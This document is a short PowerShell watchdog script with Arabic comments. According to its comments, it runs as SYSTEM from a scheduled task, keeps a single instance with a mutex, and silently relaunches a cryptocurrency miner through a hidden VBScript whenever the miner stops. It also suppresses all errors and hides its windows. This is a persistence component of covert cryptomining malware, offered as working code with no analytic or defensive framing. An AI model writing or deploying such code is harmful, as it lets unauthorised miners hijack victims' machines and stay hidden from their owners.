<#
  ring.ps1 - الحرّاس (watchdog)
  يشتغل بوضع SYSTEM من المهمة المجدولة، ويعيد تشغيل المُعدّن إن مات.
  mutex يمنع تشغيل نسختين من الحرّاس.
#>
$ErrorActionPreference = 'SilentlyContinue'
Set-Location -LiteralPath $PSScriptRoot
. (Join-Path $PSScriptRoot 'config.ps1')

$mtx = New-Object System.Threading.Mutex($false, $MutexName)
if (-not $mtx.WaitOne(0)) { exit }

$exe = Join-Path $PSScriptRoot $ExeName
$procName = [IO.Path]::GetFileNameWithoutExtension($ExeName)

function Start-Miner {
  $a = @('-ExecutionPolicy','Bypass','-NoProfile','-WindowStyle','Hidden','-File', (Join-Path $PSScriptRoot 'hid.vbs'))
  Start-Process -FilePath 'wscript.exe' -ArgumentList ('"' + (Join-Path $PSScriptRoot 'hid.vbs') + '"') -WindowStyle Hidden
}

while ($true) {
  if (-not (Get-Process -Name $procName -ErrorAction SilentlyContinue)) {
    if (Test-Path -LiteralPath $exe) { Start-Miner }
  }
  Start-Sleep -Seconds $WatchdogSec
}
